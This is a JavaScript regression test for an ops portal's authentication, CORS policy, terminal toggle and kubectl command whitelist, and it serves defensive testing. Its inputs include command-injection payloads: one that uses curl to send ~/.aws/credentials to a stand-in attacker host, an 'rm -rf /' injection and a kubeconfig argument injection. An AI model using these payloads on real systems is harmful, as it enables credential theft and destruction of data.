/**
 * 回归测试：P0-1（无鉴权 / 暴露交互式 shell）+ P0-2（命令注入）
 *
 * 运行：node ops-portal/test/security-regression.mjs
 * 需要服务已在 8099 端口启动，且 OPS_TOKEN=test-token-1234567890
 */
const BASE = process.env.OPS_BASE || 'http://127.0.0.1:8099';
const TOKEN = process.env.OPS_TOKEN || 'test-token-1234567890';

let pass = 0, fail = 0;
const results = [];

function check(name, cond, detail = '') {
  if (cond) { pass++; results.push(`  PASS  ${name}`); }
  else { fail++; results.push(`  FAIL  ${name}${detail ? '  → ' + detail : ''}`); }
}

async function req(path, { method = 'GET', body, token, headers = {} } = {}) {
  const h = { ...headers };
  if (body) h['Content-Type'] = 'application/json';
  if (token) h['Authorization'] = `Bearer ${token}`;
  const res = await fetch(`${BASE}${path}`, {
    method,
    headers: h,
    body: body ? JSON.stringify(body) : undefined,
  });
  let data = null;
  try { data = await res.json(); } catch { /* noop */ }
  return { status: res.status, data, headers: res.headers };
}

console.log(`\n=== ops-portal 安全回归测试 (${BASE}) ===\n`);

/* ── P0-1：HTTP 层鉴权 ───────────────────────────── */
console.log('[P0-1] HTTP 鉴权');

const noToken = await req('/api/clusters');
check('无 token 访问 /api/clusters → 401', noToken.status === 401, `实际 ${noToken.status}`);
check('401 响应带 WWW-Authenticate',
  !!noToken.headers.get('www-authenticate'),
  noToken.headers.get('www-authenticate') || '(缺失)');

const badToken = await req('/api/clusters', { token: 'wrong-token' });
check('错误 token → 401', badToken.status === 401, `实际 ${badToken.status}`);

const goodToken = await req('/api/clusters', { token: TOKEN });
check('正确 token → 200', goodToken.status === 200, `实际 ${goodToken.status}`);

const healthNoTok = await req('/health');
check('无 token 访问 /health → 401', healthNoTok.status === 401, `实际 ${healthNoTok.status}`);

const healthTok = await req('/health', { token: TOKEN });
check('有 token 访问 /health → 200', healthTok.status === 200, `实际 ${healthTok.status}`);

// 静态资源不需鉴权（否则前端连页面都打不开）
const staticRes = await fetch(`${BASE}/`);
check('静态首页无需鉴权 → 200', staticRes.status === 200, `实际 ${staticRes.status}`);

/* ── P0-1：CORS 收敛 ─────────────────────────────── */
console.log('[P0-1] CORS 收敛');

const corsStar = await req('/api/clusters', { token: TOKEN, headers: { Origin: 'https://evil.example' } });
check('未列入白名单的 Origin 不返回 ACAO',
  !corsStar.headers.get('access-control-allow-origin'),
  corsStar.headers.get('access-control-allow-origin') || '(无，正确)');

const corsSame = await req('/api/clusters', { token: TOKEN, headers: { Origin: `${BASE}` } });
check('未配置白名单时同源 Origin 也不返回 ACAO',
  !corsSame.headers.get('access-control-allow-origin'),
  corsSame.headers.get('access-control-allow-origin') || '(无，正确)');

/* ── P0-1：终端能力默认关闭 ─────────────────────── */
console.log('[P0-1] 交互终端默认禁用');

/* ── P0-1：终端能力开关 ─────────────────────────── */
console.log('[P0-1] 交互终端开关');

const terminalOn = process.env.OPS_ENABLE_TERMINAL === '1';

if (!terminalOn) {
  const termExec = await req('/api/terminal/exec', {
    method: 'POST', token: TOKEN,
    body: { context: 'kind-ops-mgmt', namespace: 'default', args: ['get', 'pods'] },
  });
  check('终端关闭时 /api/terminal/exec → 403',
    termExec.status === 403, `实际 ${termExec.status}`);
}

/* ── P0-2：命令注入 ─────────────────────────────── */
console.log('[P0-2] ArgoCD 同步命令注入');

const INJECT = 'x; curl attacker.tld/$(cat ~/.aws/credentials)';
const inj = await req('/api/argocd/sync', {
  method: 'POST', token: TOKEN,
  body: { context: 'kind-ops-mgmt', app: INJECT },
});
check('注入 app 名被拒绝（400）',
  inj.status === 400 && /非法字符|app/.test(inj.data?.error || ''),
  `status=${inj.status} error=${inj.data?.error}`);

const injCtx = await req('/api/argocd/sync', {
  method: 'POST', token: TOKEN,
  body: { context: 'kind-biz-prod-regiona; rm -rf /', app: 'demo-app' },
});
check('注入 context 被拒绝（400）',
  injCtx.status === 400 && /非法字符|context/.test(inj.data?.error || ''),
  `status=${injCtx.status} error=${inj.data?.error}`);

// 参数注入：以 '-' 开头的 context 会让 kubectl 改用别的 kubeconfig
const dashCtx = await req('/api/argocd/sync', {
  method: 'POST', token: TOKEN,
  body: { context: '--kubeconfig=/tmp/evil', app: 'demo-app' },
});
check("以 '-' 开头的 context 被拒绝（400）",
  dashCtx.status === 400,
  `status=${dashCtx.status} error=${dashCtx.data?.error}`);

/* ── P0-2：kubectl 子命令白名单（终端开启时才走得到） ── */
console.log('[P0-2] kubectl 子命令白名单');

if (!terminalOn) {
  // 终端关闭 → 白名单根本走不到（已在上面断言 403）
} else {
  // 终端已启用 → 白名单必须仍然拦住危险子命令
  for (const [verb, label] of [['delete', 'delete'], ['exec', 'exec'], ['edit', 'edit'], ['apply', 'apply']]) {
    const r = await req('/api/terminal/exec', {
      method: 'POST', token: TOKEN,
      body: { context: 'kind-ops-mgmt', namespace: 'default', args: [verb, 'pod', 'x'] },
    });
    check(`危险子命令 ${label} 被白名单拒绝（400）`,
      r.status === 400 && /不允许的子命令/.test(r.data?.error || ''),
      `status=${r.status} error=${r.data?.error}`);
  }

  const dashArg = await req('/api/terminal/exec', {
    method: 'POST', token: TOKEN,
    body: { context: 'kind-ops-mgmt', namespace: 'default', args: ['get', 'pods', '--', '--kubeconfig=/tmp/evil'] },
  });
  check('args 含 "--" 被拒绝（400）',
    dashArg.status === 400, `status=${dashArg.status} error=${dashArg.data?.error}`);

  const metaArg = await req('/api/terminal/exec', {
    method: 'POST', token: TOKEN,
    body: { context: 'kind-ops-mgmt', namespace: 'default', args: ['get', 'pods', '; curl evil.tld'] },
  });
  check('args 含 shell 元字符被拒绝（400）',
    metaArg.status === 400, `status=${metaArg.status} error=${metaArg.data?.error}`);

  // 合法命令应放行（kubectl 找不到 context 时返回 ok=false，但请求本身不该被拦）
  const okReq = await req('/api/terminal/exec', {
    method: 'POST', token: TOKEN,
    body: { context: 'kind-ops-mgmt', namespace: 'default', args: ['get', 'pods'] },
  });
  check('合法只读命令不被白名单拦截',
    okReq.status === 200,
    `status=${okReq.status} error=${okReq.data?.error}`);
}

/* ── 汇总 ────────────────────────────────────────── */
console.log('\n────────────────────────────────────────');
console.log(results.join('\n'));
console.log('────────────────────────────────────────');
console.log(`\n通过 ${pass} / 失败 ${fail}（共 ${pass + fail} 项）\n`);

process.exit(fail === 0 ? 0 : 1);
